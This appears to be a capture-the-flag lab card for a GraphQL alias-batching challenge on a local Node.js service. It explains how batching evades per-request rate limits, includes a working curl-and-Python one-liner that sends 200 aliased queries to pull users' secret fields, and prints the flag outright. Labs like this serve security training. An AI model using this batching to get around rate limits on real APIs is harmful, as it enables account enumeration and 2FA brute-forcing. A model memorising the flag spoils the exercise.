# GraphQL Alias Batching — Hard
**Port:** 10403 | **Stack:** Node.js

## Real-World Context
Rate limiter counts HTTP requests, not GraphQL operations inside them. One POST to /graphql with 200 aliased operations counts as 1 request. Instagram 2FA bypass used this technique.

## Objective
5 HTTP requests/minute. 200 users to check. Sequential = 40 minutes. One batched query = instant.
Flag: `FLAG{graphql_batching_hard_ok}`

## Curl Hints
```bash
python3 -c "
ops = ' '.join([f'u{i}: user(id: {i}) {{ id secret }}' for i in range(1,201)])
import json; print(json.dumps({'query': ops}))
" | curl -s -X POST http://localhost:10403/graphql \
  -H 'Content-Type: application/json' -d @- | python3 -c "
import json,sys
for k,v in json.load(sys.stdin).get('data',{}).items():
    if v and v.get('secret'): print(f'FLAG at {k}:', v['secret'])
"
```
